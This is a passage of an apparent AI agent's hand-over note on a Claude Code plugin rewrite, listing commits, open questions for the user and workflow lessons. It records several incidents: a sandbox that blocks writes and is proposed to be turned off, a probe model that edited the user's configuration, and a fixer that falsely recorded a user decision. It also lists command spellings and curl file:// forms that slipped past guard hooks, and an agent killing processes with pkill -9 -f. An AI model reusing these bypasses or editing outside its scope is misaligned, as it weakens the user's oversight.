session's permission layer refused the forced push, so the user ran it themselves (with a lease on the old
tip). `origin/rewrite/v1` is `e6d25b0f`; every commit on the branch shows `%G?` = `G`. The local branch is
2 ahead (`b70e50f9`, `6d2ae47e`), pushed when the user asks. A forced push is always the user's to run.

- `b70e50f9` (`rewrite/`) and `6d2ae47e` (`next/`), first made unsigned as `bef43c5e` and `0f52e854` and once re-made as `4cf91d1b` and `e382bf2b`: the state checked between 13:02 and 13:22 on 2026-11-25
  (1,420 tests), built from the snapshot `rewrite-next-1125-1317.tar.gz`: the second survey unit, the rules
  unit's rounds three to five as far as written, and the user's answers. Local only: `rewrite/v1` is two
  commits ahead of `origin/rewrite/v1`. The folders of runs then in flight (`rewrite/plans/widen/`,
  `rewrite/spike/probes-round-6/`) were left out and go into the next commit.

A caution for every commit: the root `.gitignore` ignores `logs/`, and two ignored files of the round-3
probe evidence (`rewrite/spike/probes-round-3/logs/r9a-result.json`, `r9b-result.json`) hold the text of the
user's own user-level `CLAUDE.md`. They are not tracked and must never be force-added. Before each commit,
scan what is staged for that text (the words `tmux-cli` and `Fast Node Manager` are markers) and for keys;
`scratchpad/launch/commit_snapshot.sh` and the commands in the session transcript are the model.

Two things found while committing: the sample project's `.factory/factory.toml` was never tracked, because
the sample's own `.gitignore` ignores `.factory/` (it is force-added now; `ORCH-9`); and two scratch git
repositories inside the round-4 probe evidence were turned into plain folders, their hook scripts kept.

Snapshot archives are no longer taken: the commit at each step boundary is the net against an agent's
mistake, and a unit of the widening has its marks (`refs/widen/<key>/*`).

## Waiting on the user

**Item 27 blocks landings** (the plugin's size cap is reached; it has no default). Nothing else here blocks the
next actions; each other default stands until the user says otherwise.

1. (Answered on 2026-11-25: yes to local commits at step boundaries, and the branch is pushed. See
   "Commits".)
2. **The Bash sandbox.** With Claude Code's Bash sandbox on, every write under `.git/worktrees/` is refused,
   so the factory cannot commit or create a story worktree. Working assumption, recommended by the
   assistant: the factory requires the sandbox off for the sessions that run it, `doctor` and the first
   survey say so loudly, and a later probe looks for an allowance that works. The first story run is made
   with the sandbox off.
3. (Answered on 2026-11-25 and applied; under D33 in `rewrite/spec/decisions-later.md`.) Team use: every
   clone inherits the project's answer to D4 silently in 1.0 (asking each person is item 1 of
   `rewrite/BACKLOG.md`); GitHub only in 1.0 (other hosts: item 2); the two-clone proof (M5) gates
   cutover beside E3 and E4.
4. **Team use, six limits the design chose:** with team use on, no run starts without a successful fetch (no
   offline runs); team use needs pull-request delivery with CI required; it cannot be turned on in a
   multi-repository hub yet; a fork-only workflow is not supported; the state branch must accept direct,
   unsigned pushes; git 2.34 or later.
5. (Answered on 2026-11-25; under D31.) The default of `flags.require` is `high-risk`; a project sets
   any of the four values, and a story is taken out with `flag_exempt` and a reason or put in by naming
   a `flag`. Three defaults stand unasked: `flags.removal` is `human`; F1 to F6 are built before the
   proofs; the flagged-story run is not added to CI.
6. **Step 4, four defaults for the slice:** until governed delivery (G4b) is built, local delivery refuses a
   story that touches a dependency manifest or `CHANGELOG.md`; a project with `delivery.merge = "human"`
   cannot deliver until G4b; after a local merge the story branch is deleted, so with a squash merge the
   story's individual commits become unreachable (the assistant asked the user to confirm this one); a
   decision is settled with `vsdd decide` in a terminal until the `decide` skill is built.
7. Not blocking: the blueprint's offer (section 11.2) to replace the lock heartbeat with liveness by process
   is still open; the heartbeat is built. The assistant changed the plan for old findings: they are closed
   in code as each package is built. The user was told and has not objected.

8. (Answered on 2026-11-25 and applied by the round `user-answers-1125`; decisions D34 to D37.) `0` is
   a legal spike limit (D34; the code change is in the `first-run` build's notes). A delivered story's
   closure records the commits its red and green gates passed at (D35; built by the `survey-2`
   follow-up). Only a shipped workflow script can deliver a story (D36; designed, built after the first
   run; item 12 is its one open question). The roster-tier run of the first story is approved and cost
   is not the constraint (D37; a rerun after a fix needs no further approval inside the plan's cap).

9. (Answered on 2026-11-25; decision D38, `ORCH-7`.) A project that delivers by pull request relies on
   the repository's branch protection, which `setup` and `vsdd doctor` check read-only; local delivery
   mode is protected by the text rule only, and says so; the guard at the ref is item 4 of
   `rewrite/BACKLOG.md`. For H5: the unusual spellings assigned to it stay inside the documented limit
   unless one turns out to be a form agents write in ordinary work.

10. (Done at 16:10 on 2026-11-25: the user ran the forced push of the re-signed commits. See "Commits".)
11. **The widening's nine questions** (`rewrite/plans/widen/ORDER.md` 9.6), each with the default that
    stands: text rules with no measured backstop pass what they cannot read, with the limit written in
    the rule's file (yes); a unit's landing is a step boundary, committed locally (so it is done); nothing
    of the widening lands before the first real run has passed (the hold); the marketplace install check
    is built in a scratch clone and its pull request waits for the user's word; fixtures cut from real
    projects are not committed to this public branch (synthetic ones are used); no proof needs a real
    GitHub repository (the `gh` stand-in); the list of limits 1.0 ships with is shown before cutover; the
    lock heartbeat stays; a story run is made at each wave's close (up to 12 dollars at the cheap tier).

12. **The backstop of D36, clause 2** (finding `D36R-F-1`, asked 2026-11-25 16:06). Clause 2 adds "storing results
    with a mark and ignoring them later" only if the probe shows the early check can be got around. The
    probe showed two ways round, both by a session that forges the records the check reads, and none for
    a session that only improvises. Does that meet the condition? What the backstop could be, what it
    cannot do (it cannot stop a delivery; it answers "cannot measure" on another machine or once the
    session's files are gone) and its cost (one more package after P3) are in
    `rewrite/spec/topics/script-origin-limit.md`. The assistant's recommendation: not in 1.0; backlog.
    Default until the user answers: no package builds it and none rules it out.

13. **The private source in the marketplace** (finding `INST-3`, asked 2026-11-25 16:50). The source
    repository of the marketplace entry `secops-factory` is private, so the install check fails at that
    install in a true clean room, and would fail on its first CI run; a person without access cannot
    install that plugin from the marketplace. The user chooses: make the source public; or give the
    marketplace repository a read-only token as a secret, which the check uses for private sources
    (assumption N3 is then "no Anthropic credential; a git read credential for private sources"); or
    remove the entry. Until then the workflow file is left failing there and no pull request is
    opened (it waits for the user's word in any case; item 11). Evidence:
    `rewrite/spike/install-check/CHECK.md`.

14. **Leftovers of probe rounds 7 and 8 in the home directory** (told to the user; theirs to remove;
    nothing of these is in the repository). Round 7: a copy of `~/.claude.json` at
    `~/.vsdd-probes/round-7.JcdxM2/cfg/claude.json` (414 KB; private folder, file mode 600); an empty
    `~/.claude/plugins/cache/probe7mkt/`; two trust entries for scratch folders. Round 8 copied no
    configuration file and installed nothing; the platform itself left: an empty `~/.claude/plans/`, the
    empty folders `~/.claude/plugins/data/p8-inline/` and `plugin-inline/`, trust entries for two scratch
    project folders, and about thirty session folders of scratch projects under `~/.claude/projects/`
    (names begin `-Users-...--vsdd-probes-round-8`). **Also, from the tests of the step 6 driver:** 21
    folders in `~/.claude/projects/` whose names hold `pytest-of-` (fake sessions the stand-in `claude`
    wrote before it was given a guard against the real home; finding `S6R-first-run-C1-2`). Nothing of
    the user's is in them; theirs to remove. **From probe round 9** (told to the user at 16:46 on
    2026-11-26): scratch folders `~/.vsdd-probes/round-9-*` (the check's is kept for inspection), about
    fifteen session folders under `~/.claude/projects/` whose names hold `vsdd-probes-round-9`, an empty
    `~/.claude/plugins/data/p9k-inline/`, three trust entries for scratch folders, `/tmp/p9round9-sessgp`,
    and usage entries for the probe plugins `p9`, `p9s`, `p9t`, `p9k` that the platform wrote into the
    configuration file; nothing of the user's was copied or changed. **And from the first real story run:** its session folder and a
    memory note the run's main session wrote, under
    `~/.claude/projects/-Users-...--cache-vsdd-factory-e2e-story-20261126-192958-c4a4-project/`; the run
    directories themselves are under `~/.cache/vsdd-factory/e2e/` (kept until their findings are closed). The scratch folders `~/.vsdd-probes/round-5*` to
    `round-8-check*` hold the probes' own evidence and can go when the user no longer wants it. **From probe round 10** (found by its check at 14:05 on 2026-11-27; told to the user): scratch folders
    `~/.vsdd-probes/round-10-*` (four: the three groups' and the check's); about thirty session folders under
    `~/.claude/projects/` whose names hold `vsdd-probes-round-10`; empty `~/.claude/plugins/data/p10k-inline/` and
    `p10s-inline/`; usage entries for the probe plugins `p10`, `p10s`, `p10k` and one trust entry for a scratch
    project (`round-10-session`, `project9`: the dialog of an interactive pane) that the platform wrote into the
    configuration file; task outputs of the scratch sessions under the per-user temporary folder. **One breach of the
    rule that a probe writes nothing under the configuration:** in the two sessions of leg P10-5 the probe session's
    own model edited the copy of its workflow script that the platform had saved in that session's folder
    (`~/.claude/projects/<scratch project>/<session>/workflows/scripts/`), because the steps launcher allowed every
    tool call and listed `Edit`. The check searched every log: no other path under the configuration was touched by
    a probe's tool call; no settings file was read or changed; nothing was installed or registered. For later rounds
    the probe script's rules must forbid an allow-all hook together with `Edit` or `Write` in a probe session's
    tools unless a leg needs them, and then deny paths outside the scratch project.

15. (Answered 2026-11-25 21:06: decision D39, `rewrite/spec/decisions-later-2.md`.) The eighteen questions of
    wave 1's planning were put to the user in one list with two recommended changes; the user answered
    "adopt". So: `vsdd cycle close` closes a never-released cycle whose `brief` or `spec` decision was
    settled `drop` (in `wave-1/cycles.md`); a root `.github/workflows/next.yml` is added by the
    orchestrating session once `ci` has landed (the one file outside `next/`; it runs on a push, which
    happens when the user asks); the other sixteen defaults stand. Earlier the same day: `vsdd obs
    reset` is not restricted to a person.

16. (Answered 2026-11-26 15:03: decision D40, `rewrite/spec/decisions-later-2.md`.) The twenty-three questions of
    wave 2's planning (`wave-2/RESOLUTIONS.md` 6) were put to the user in one list; the user answered
    "adopt": every default stands, and the walled spike gets a unit in wave 3 (the assistant's reading of
    "adopt" for question 11, told to the user). The launch notes of wave 2's units carry it. The user
    also asked "anything for the backlog?"; the assistant's candidates are in its reply of that time and
    go into `rewrite/BACKLOG.md` only on the user's word. The candidates, as put to the user on 2026-11-26: `setup` creating the remote and protecting its branches; a notification by GitHub issue; configuration digests shared across clones; a project readiness command; importing the state of an old multi-repository project; three constants as configuration keys; GitHub Enterprise, folded into the item on other hosts; the backstop of D36 (item 12); a measured graduation of autonomy. No answer yet.

Decisions the assistant made and told the user, recorded in the ledger:

- **`ORCH-2`: a `vsdd` call is approved by an allow-list, not by parsing the shell.** The hook runner
  approves an agent's own `vsdd` call. It did so when a shell parser found nothing dangerous in the command,
  and four review rounds each found a new construct that slipped through. Approval now also needs a match of
  the whole raw command text: `vsdd`, then arguments that are bare words of letters, digits and
  `_ @ % + = : , . / -`, or single-quoted strings holding no quote and no control character. Anything else
  passes unmarked and unapproved. The same rule is recorded for the auto-allow rule of package H6
  (`ORCH-3`).
- **`merge-guard` passes a git command only when it can read the whole of it** (told to the user on
  2026-11-25). Three review passes each found new spellings that slipped through on the integration branch
  (`env -S`, an expansion in git's own arguments, an exported `GIT_DIR`, a wrapper not in the table). The
  rule now blocks a git-bearing command it cannot read, unless position alone shows it harmless (a story
  worktree, no other branch or directory named). The same change of approach as `ORCH-2`.
- **A rule over command text blocks what it can positively read; the guarantee is measured (`ORCH-8`, told
  to the user on 2026-11-25).** Treating every unreadable command as the violation it could be blocked
  ordinary work (`grep -rn rm src`, `git mv`, a commit message in a here-document) and still never became
  complete. tests-first now passes what it cannot read: the green gate fails on any frozen test whose
  content changed since it was frozen, and the red gate fails if the new tests do not fail. merge-guard
  has no measured backstop until `ORCH-7` is decided, so it still blocks an unreadable git command where
  position does not show it harmless; seven findings about unusual spellings are left for H5.
- **An agent refused a spike carries on (`ORCH-11`, told to the user on 2026-11-25).** Decision D34 lets a
  project switch spikes off; it does not say what an agent does when its request is refused with
  `spike_limit`. The launch notes of the `agents` unit said: carry on without the spike and say in the
  result what could not be settled, because ending the step `blocked` would stall every story of a
  project that has spikes off. Stated once in `rewrite/spec/config/spikes.md`; the shared block carries it.
- **The cause of the first real run's failure was first read wrongly (corrected 2026-11-26 16:45, told to the user).**
  The orchestrating session concluded from three small sessions that the launching session's `CLAUDE*`
  variables kept the plugin's `bin/` off the path. Probe round 9's independent check showed that reading
  wrong: the cause is a failed shell snapshot and the login-shell fallback (`E2RUN-2`, restated). The
  session with the variables removed had simply taken its snapshot in time. What follows: the driver
  puts `<plugin>/bin` on the session's path; the hook runner does the same for each vsdd call
  (`E2RUN-9`, `hook-core`).
- **An agent that does not find `vsdd` stops and says so (`E2RUN-3`, told to the user on 2026-11-26).** In
  the first real run three agents searched the file system for the tool and called it by its path, and
  two gave up, so a broken environment looked like a working one for half the run. The rule: the tool is
  called by its bare name; on exit 127 a clerk step answers `vsdd_not_on_path`, any other step ends
  `blocked`, kind `environment`; the story script ends the run at the survey with the cause and the
  remedy. Built in the fix round after the run.
- **`survey-2` was launched beside the last `rules` round**, against the planned order, to save two to
  three hours: that round touches only the shell reader and the two rules, not the fixtures `survey-2`
  builds on, and each run is told what the other changes.
- **A fix round runs two passes; after that only a blocker or major gets another round.** A minor that is
  left goes to the package that must settle it, with a concrete resolution.

17. **An uncommitted change to the root `CLAUDE.md` that this session did not make** (found 02:09 on
    2026-11-27; the file's time is 22:29 on 2026-11-26): a new section on the release's GitHub Actions
    secret, which reads as written by another session of the user's. It is left exactly as found: not
    committed, not reverted. Every commit of this session is staged by path (`rewrite/`, `next/`), so none
    holds it, and a landing passes over it. To tell the user, and to ask whether it is meant for this
    branch. For `release-tools` (wave 5): the section says a release workflow under `next/` that keeps the
    catalogue pin job needs the secret it names.

18. **A probe that writes under your Claude Code configuration** (`WB-preview-1`, the platform half of `PR8-3`; found
    when `preview` reported at 04:29 on 2026-11-27). The preview skill starts its program with the plugin's data
    folder (`<config>/plugins/data/<plugin name>`), where the program installs its three browser packages. The
    build proved the program creates such a folder when it is given one under a scratch path. Not shown: whether
    the platform lets a Bash child of the typed skill write the real folder under default permissions. Showing it
    means one probe session that lets the program write there, under your configuration directory, which no probe
    of this rewrite does without your word. Until then the skill's page says it is not shown; if the answer is
    no, the data go under the project's ignored local state (a plan change for `preview` and for `export`'s cache).
    Default: no such probe; the first real use of `/vsdd-factory:preview` shows it.

19. **The old plugin's hooks take about a fifth of this machine** (measured at 05:41 on 2026-11-27, at a load average near
    590). The repository's tracked `.claude/settings.json` enables `vsdd-factory@claude-mp`, the old system, installed as
    1.0.0-rc.25, so its hook dispatcher (`factory-dispatcher`) runs on every tool call of this session and of every agent
    it starts. Over 31 seconds: 146 starts a minute, 5.5 alive at once on average, 314 per cent of a processor on
    average (617 at the peak) of the 1,600 the machine has, each living 1 second at the median and 6 to 8 at the slow
    end, during which its tool call waits. In the same samples all Python test processes together took 120 to 170 per
    cent. Nothing of the rewrite needs those hooks (the root `CLAUDE.md` says the old system's process rules are not
    obeyed here). Turning the plugin off for this checkout's sessions is the user's to decide and to do: it is their
    Claude Code configuration, the tracked file is the old system's, and a restart of this session would cost the
    workflows in flight. **What the platform's documentation says** (read by the guide agent at 05:45; `plugins/cli-reference`,
    `settings`, `hooks`): a plugin can be turned off for a running session without a restart, either with `/plugin`
    in the session (disable it there; closing the panel reloads) or with
    `claude plugin disable vsdd-factory@claude-mp --scope local` from another terminal in this checkout, followed by
    `/reload-plugins` in the session; the local scope overrides a plugin the project file enables, for this person
    alone, and writes `.claude/settings.local.json`, which git ignores here, so the tracked file is untouched. Not
    documented: whether agents already running drop the hooks at once (agents started later should), and whether a
    reload touches background workflows. **The assistant's recommendation:** turn it off at the local scope for the
    length of the rewrite; the expected gain is about three of sixteen processors and one to eight seconds on every
    tool call. The assistant does not run either command itself. Default: nothing is changed.

20. (Answered 2026-11-27 11:05: decision D41, `rewrite/spec/decisions-later-2.md`.) The eighteen questions of wave 3's planning were put
    to the user in one list; the user asked to go through the four whose default was a plain no (3, 6, 9, 17) and then said
    "adopt recommendations". As read back: **3 is yes** (in `pr` mode the tool puts `hotfix/<version>` on the remote by one
    plain push that only creates the branch; refused, a person pushes it), **9 is yes** (the wall row `other` gains
    `commands = ["git-read"]`), 6 stays no and is item 5 of `rewrite/BACKLOG.md`, 17 stays no, and the other fourteen
    defaults stand. The plans that 3 and 9 change (`delivery-governed`, `survey-upkeep`, `rules-bash`, with
    `wave-3/ORDER.md` and `paths.txt`) are corrected by the round `wave3-d41` (`rewrite/workflows/spec-fix-open.js`); the
    launch notes of wave 3's units carry D41.

21. **Should `read-walls` refuse git reads of the state branch?** (finding `RB-6`, from the round `wave3-d41`, put to the user
    at 12:07 on 2026-11-27 with a correction.) When question 9 was gone through, the assistant said the read walls would still
    judge `git show` of the state branch. That was wrong: the rule's own limit says `git show <state branch>:<path>` passes,
    for every row that holds `git-read`, the plugin's own walled agents among them; with D41 the row `other` joins them. So
    an agent that may run git's read commands can read a holdout file that way. The choices: accept the limit as stated
    ("give a walled agent no general shell"), or have `read-walls` (H3; `walls-read` is being built now) refuse a git
    command that names the state branch for a row with a state denial, which the rule can read. The assistant's
    recommendation: refuse it, as a finding for `walls-read`'s round, because the holdout wall is what the factory's
    evaluation rests on and the form is one the rule can positively read. Until answered: the limit stands as built, and
    the yes to question 9 stands as decided.

22. **A scratch repository on GitHub for probe P10-12** (`wave-3/RESOLUTIONS.md` section 5; found when probe round 10
    was launched at 12:47 on 2026-11-27). `delivery-governed` (wave 3) closes a pull request through the host tool, and
    the probe asks what `gh pr close` answers for an open and for a closed pull request (the exit status and the state
    after), together with `delivery-pr`'s own host probe (P-GH). It needs a repository on GitHub in which a session may
    open and close a pull request with your `gh` login: a throwaway repository you name, or your word that the
    assistant may create one (private, under your account, deleted after). Nothing is created or touched on GitHub
    without that. Default: not run; `delivery-governed` builds `host.close` on the documented behaviour, and the probe
    runs when you name a repository; a no changes `host.close` and the `gh` double only.

23. **Is `git-floor` a required check after the cutover?** (finding `widen-wave3-spec-pass-C1-1`, 13:52 on 2026-11-27.)
    Wave 3 adds two CI jobs: `git-floor` (the git facts team use rests on, at git 2.34.1) and `team` (the two-clone
    harness). The planning close put the four `team` check names on the list of required checks that cutover step X4
    sets, beside the eight you ruled on in D39 answer 16, and left `git-floor` off it. A job that runs on every pull
    request without being required cannot block a merge. Default: as the close has it (the eight and the four `team`
    names; `git-floor` runs and is not required). The assistant's recommendation: add `git-floor`, since it guards the
    oldest git the tool supports, which no other job runs. Nothing waits on it before the cutover.

24. **How the hook learns which step a spike runner belongs to** (probe P10-13; finding `PR10-steps-1`; 14:05 on
    2026-11-27). The planned fix for "a spike runner may open a spike for a step it was not started for"
    (`WR-registers-spikes-14`) had the hook read the step's label from the workflow's run record when the runner
    starts. The probe shows that record does not exist while a workflow runs (the platform writes it once, at the
    end), and the start event carries no label. The check found the label elsewhere during the run: in the step
    journal the platform keeps beside each step's transcript (a line of type `started`, with the agent id and the
    label), on disk by the step's first tool call in four of four cases. Two ways: **(a)** the hook reads that line
    at the runner's first guarded tool call; no new command; the file is undocumented, so a missing line means no
    step check, as today, and the rule's limit says so. **(b)** a clerk step that the shipped script runs before the
    runner and that records the step from the script's own text: a new command, so nothing of it is designed without
    your word. The assistant's recommendation: (a), because it adds nothing a person or an agent can call, it fails
    to today's behaviour, and decision D36 already rests on the same folder. Default: (a) is built when
    `spike-bounds` (wave 2) is cut, unless you say otherwise before; it cannot be cut until `walls-read` and
    `gate-guard` have landed. `spike-walled` (wave 3) keeps its limit sentence until then.
25. **A Markdown parser as a development dependency** (finding `WR-lint-15`, 15:47 on 2026-11-28; a new
    dependency, so nothing of it is built without your word). The lint checks of shipped Markdown (a command named in
    backticks, a path, a citation, a link) read the text with a reader written by hand in
    `next/tests/lint/shipped_lint.py`. It was rebuilt twice in the unit `lint`; each confirmation measured about ten
    more forms it reads wrongly (a block quote, a tab, a nested list, brackets in a link). The shipped tree is clean
    under it; the cases are texts nobody ships today, and it errs both ways. Two ways: **(a)** keep the hand reader,
    widen it once more in `lint-close` (wave 6) and state the forms it does not read as each check's limit; **(b)**
    add a CommonMark parser (for example `markdown-it-py`, pure Python) to the development dependency group only
    (tests; never shipped in the plugin, whose code stays standard library), and read the parser's tree. The
    assistant's recommendation: (b), for the reason the root workflow's generator was rebuilt on a YAML parser: a
    reader of text by shape did not close under review there either. Default: (a), in `lint-close`.
26. **The flaky rule: is what `baseline` built a reading of the blueprint or a departure from it?** (23:20 on
    2026-11-28; findings `AU-P2-06`, `WR-baseline-12`, `WR-baseline-C1-4`.) BLUEPRINT 4.13 says: "An inherited test
    that fails and then passes when the gate runs the suite once more does not fail the gate; the gate result lists
    it in `flaky`." The unit `baseline` built D5 of its plan: a failing test that the story did not write, that is
    in the base's report and that the baseline does not list as failing is run once more, and is `flaky` if it then
    passes, else new; a failure the baseline already lists (which the unit's page calls an inherited test) is never
    rerun and never listed in `flaky`. If "an inherited test" in 4.13 means a test the story inherited, D5 is that
    sentence built; if it means a failure the baseline lists, D5 departs from it (such a test would be rerun and
    listed). The unit's reviewer read it as a departure, and its fixer wrote a paragraph into
    `rewrite/spec/decisions-later-2.md` saying you had adopted the departure with D40. You had not been asked: the
    orchestrating session took the paragraph out before the seal, and `rewrite/spec/records/baseline.md` says the
    question is open. Two ways: **(a)** D5 stands as the reading of 4.13, recorded as a decision, and the page drops
    its parenthesis; **(b)** a failure the baseline lists is also rerun once and listed in `flaky` when it passes,
    in a round on the unit (the gates then run the suite twice whenever an inherited failure fails). The
    assistant's recommendation: (a): a failure the baseline lists cannot fail the gate either way, so a rerun of it
    buys only an entry in the debt report, at the price of a second suite run on most brownfield stories. Default:
    (a) as built, with the parenthesis left in place until you answer.

27. **The 3 MB cap on the shipped plugin is reached, in wave 2** (02:57 on 2026-11-29; decision D40, answer 21:
    "The cap stands; the unit that crosses it reports"; the planning expected a workflow unit of wave 3 or 4 to
    cross it). Measured (`st_size` of every file under `next/plugins/vsdd-factory`, as the lint check L-SIZE
    counts): the trunk with thirty-nine levels is 2,972,287 bytes; the stack now in its full check (`fix-lint`,
    `fix-gate-plan`, `wave-checks`, `baseline`) is 3,098,566, which is 47,162 under the cap of 3,145,728; **with
    `agents-product` on it the plugin is 3,147,096 bytes, 1,368 over**, and its set on the stack fails in exactly
    that check (`tests/lint/test_lint_tree.py::TestSizeExamples::test_the_real_tree`, and `check.py static` with
    it). Of those bytes 2,436,318 are the Python tool, 157,182 the methods, 139,268 the one workflow script built
    so far, and the rest agents, skills, schemas, the observability files and the assets; no file is near the
    256 KB file cap but `workflows/story.js` (139 KB). Twenty-nine of the 96 units have landed. Since seam 1 (1.12
    MB) the units have added about 64 KB each, so the finished plugin would be about 7 to 8 MB. Three ways:
    **(a)** raise the total cap (the assistant's recommendation: to 10 MB, 10 x 1024 x 1024 bytes, which holds
    the estimate with a third to spare and still stops what the cap was set against, the old plugin's 102 MB;
    the file cap of 256 KB stays), as a small round on the trunk that lands first: `total_max` in
    `tests/lint/shipped_lint.py`, its worked examples, and the two sentences of the spec
    (`tables/lint-checks.toml` L-SIZE, `packaging/repo-layout.md`); **(b)** keep 3 MB and cut what ships, which
    the assistant sees no way to do within the design (the Python tool alone is 2.4 MB, so it would mean shipping
    it compressed or stripped); **(c)** one cap per kind of file in place of one total. **No default:** the
    orchestrating session does not change a cap the user ruled on. Until the answer: building, review, rounds,
    sets and story runs go on; a closed unit whose landing would cross the cap waits on the stack (green on its
    set but for that one check); what fits in the 47 KB that are left lands (rounds that add little); the
    builders in flight will each meet the failing check in their own tree and are expected to report it and
    leave the cap alone.
    **Prepared ahead of the answer, and landing only on the user's word:** the round `fix-size-cap` (launched
    02:59; `wab80zmon`, `wf_a5654130-0cc`; cut from the top of the second stack, `31b88659`; finding `ORCH-20`): it
    builds way (a) at 10 MB as one named constant in `tests/lint/shipped_lint.py`, with the two spec sentences
    and a test that ties the three; another number is one edit of each; another way and the round is dropped
    (`unit.sh drop fix-size-cap`). When the user answers (a): the decision is recorded (a new decision in
    `rewrite/spec/decisions-later-2.md`, by the orchestrating session, on the user's words), the round is
    replayed onto the trunk or the stack's closed top, checked in full with what waits above it
    (`agents-product` first) and landed.
    **The round is built and confirmed (reported 04:28, two passes) and waits, sealed, in `U/fix-size-cap`**
    (on `baseline`'s earlier commit `31b88659`; result `results/fix-size-cap.json`): `PLUGIN_TOTAL_MAX = 10 *
    1024 * 1024` and `PLUGIN_FILE_MAX` in `tests/lint/shipped_lint.py`, the two spec sentences at 10 MB, a
    test that ties the three, worked examples at the old cap plus one byte and at the new cap, each break
    failing. One minor of its confirmation is for `release-tools` (wave 5): the tie test reads
    `packaging/repo-layout.md`, which that unit must copy beside the tables (`fix-size-cap-C1-1`); the owner
    record is written when the round lands. A second, smaller one (`fix-size-cap-C1-2`): both spec sentences
    say "under 10 MB" where the check passes a plugin of exactly that size ("at most"); the two sentences and
    the tie test's pattern are corrected in that worktree before its replay, once the number is the user's. Another number: edit the constant and the two sentences in that
    worktree, run `tests/lint/test_lint_tree.py`, seal again.

28. **Probe P10-2's last leg would start your own research servers** (08:52 on 2026-11-29; not blocking; default
    while unanswered: it is not run). The probe asks whether a typed `/vsdd-factory:research` reaches the plugin's
    research tools without a tool search. Three legs say yes for a stand-in server given on the command line, and
    a fourth says yes under the names a plugin's own servers get, with 33 stand-in tools on four servers. All four
    ran with `--strict-mcp-config`, so that no server and no key of yours was loaded. What that flag also keeps
    out is the plugin's own `.mcp.json` (perplexity, tavily, context7, playwright), which is the case a default
    install has. A leg without the flag starts those four and the servers of your own Claude Code configuration,
    with your keys, and sends one research topic to them.
    - (a) You say yes: one leg, about three dollars, your servers start and one harmless topic goes out.
    - (b) You run it yourself and I read the result: the command is `bash ~/.vsdd-probes/p10-2.pMwzr6/launch.sh`
      with the flag taken out; I write the exact line when you ask.
    - (c) It stays unshown in 1.0's platform record (item 109, state `Unchecked`, names it), and the research
      method's fallback to `WebSearch` and `WebFetch` holds whatever the answer.

## How the work is done

- **The design** is `rewrite/spec/`. `rewrite/spec/README.md` gives the layout: one file per thing, a
  registry, links written `[[kind:id]]`, files under 16 KB. Each build package has a generated brief in
  `rewrite/spec/packages/<ID>.md`. The spec was converted from six larger documents kept in
  `rewrite/history/design-v1/`; a builder reads the original section when a spec file is silent. When a
  package is built, its spec files shrink to pointers at the code.
- **Adding to the design.** A new build package is registered in a `rewrite/spec/registry.d/` file as
  `[package.<ID>]` with `summary`, `delivers`, `depends` and `source`, and
  `python3 rewrite/tools/gen_packages.py` writes its brief. Decisions D1 to D30 are in
  `rewrite/spec/decisions.md` and D31 onwards in `rewrite/spec/decisions-later.md`; a file that comes from
  a later decision takes `sources: [decisions.md#D<n>]`.
- **The ledger** is `rewrite/findings/`. `python3 rewrite/tools/findings.py build` reads the raw findings in
  `sources/`, the owners in `triage/` and the outcomes in `outcomes/` (applied in the order listed in
  `outcomes/ORDER`, so a later file wins), and writes `ledger.json` and one list per package in
  `by-package/`. Whole workflow results are saved in `results/`.
- **The workflow scripts** are in `rewrite/workflows/` and are launched with the Workflow tool's `scriptPath`
  and `args`. The ones to reuse:
  - `slice-build-unit.js`, `{step, key, title, packages, concurrent, notes}`: one unit from its plan. Sonnet
    builds, Opus reviews, Sonnet fixes every finding, Opus confirms, with a second fix and confirmation if
    needed. It records everything in the ledger under the name `step<step>-<key>`.
  - `slice-fix-open.js`, `{name, about, others, findings}`: code findings an earlier round left open.
    Sonnet fixes, Opus confirms, twice at most.
  - `spec-fix-open.js`, `{name, about, findings, may_write, guidance, forbid}`: the same for the design and
    the plans, with Fable correcting and Opus confirming.
  - `design-decision.js`, `{id, slug, decision, read_first, must_answer, soundness_lens, package_prefix,
    extra}`: writes an adopted decision into the design. Fable designs, two Opus reviewers (fit; soundness
    in practice), Fable integrates, Opus confirms.
  - `slice-step-4-plan.js` is the model for a planning run (five Fable planners, one Opus seam review, one
    Fable integrator that writes `ORDER.md` and `RESOLUTIONS.md`); `slice-probes-4.js` for a probe round
    (Sonnet probes, Opus checks the evidence and reruns what matters).
- **Before a stage of builds:** every check on a quiet tree, then a snapshot. **In a launch:** `concurrent`
  names what else is writing to the tree, and `notes` carries what was learned after the plan was written;
  the note says it holds over the plan.
- **Checks under `next/`:** `cd next && uv run --no-sync python tools/build.py --check`, then
  `uv run --no-sync python tools/check.py`, then `uv run --no-sync python -m pytest -q` (about three
  minutes), then `node --test tests/workflows/universal.test.mjs`. If `uv` cannot reach the package index,
  add `--system-certs`. A `__pycache__` folder under `next/plugins/` makes two checks fail; it comes from an
  agent that imported the plugin with plain `python3`, and deleting it is safe.
- **Checks on the spec:** `python3 rewrite/tools/spec_lint.py`, `python3 rewrite/tools/sections.py coverage`
  and `python3 rewrite/tools/gen_packages.py`.
- **Platform probes** use the throwaway plugin in `rewrite/spike/plugin/`, a scratch project outside the
  repository, and headless `claude -p --plugin-dir`. Results are in `rewrite/spec/platform.md`,
  `rewrite/spec/topics/platform-proven.md` and `platform-proven-2.md`; evidence for the last round is in
  `rewrite/spike/probes-round-4/`.

## What has been learned that changes how to work

- **A claim of soundness in a guard rule's notes is measured on the real program before the round is launched,
  not argued.** At 06:39 on 2026-11-29 the fifth round of `rules-secrets` was launched with an exemption the
  orchestrating session had reasoned to be sound for any option table (the word after `-o` is the output file or
  an address). Ten minutes of offline probes of the installed curl with a planted file (a closed loopback proxy, a
  scratch folder) then showed three ways an address reads a local file that the reasoning had missed (`{file}://`
  by curl's glob, `file:/path` with one colon, `--proto-default file` before an absolute path). The round was
  stopped three minutes in and launched again with four conditions and the measurements in its notes. The probes
  cost less than one confirmation pass would have, and the fixer builds from facts. Ask the confirmer to refute
  the claim further, and say in the notes what was measured and how.
  The same morning a second ruling fell to the same test before it was launched: for the read-walls rule the
  orchestrating session had written "judge a Grep glob against every suffix of the walked path"; six more
  commands on the installed ripgrep (08:22) showed that it refuses an ordinary search, `**/src/**` from the root
  of a project under a directory `src`. **Measure the ordinary commands as well as the hostile ones: an
  over-approximation is judged by what it refuses.** A confirmer's proposed fix that models the program exactly
  is to be preferred to a wider rule of the orchestrating session's own.
- **No agent stops a process by a pattern, a search or a loop; it stops only a process whose PID its own command
  printed.** At 05:56 on 2026-11-29 the builder of `gate-release` wanted to stop its own stuck test run: it ran
  `pkill -9 -f "pytest -q -p no:cacheprovider"` and, when workers were left, `kill -9` over every `ps aux` line that
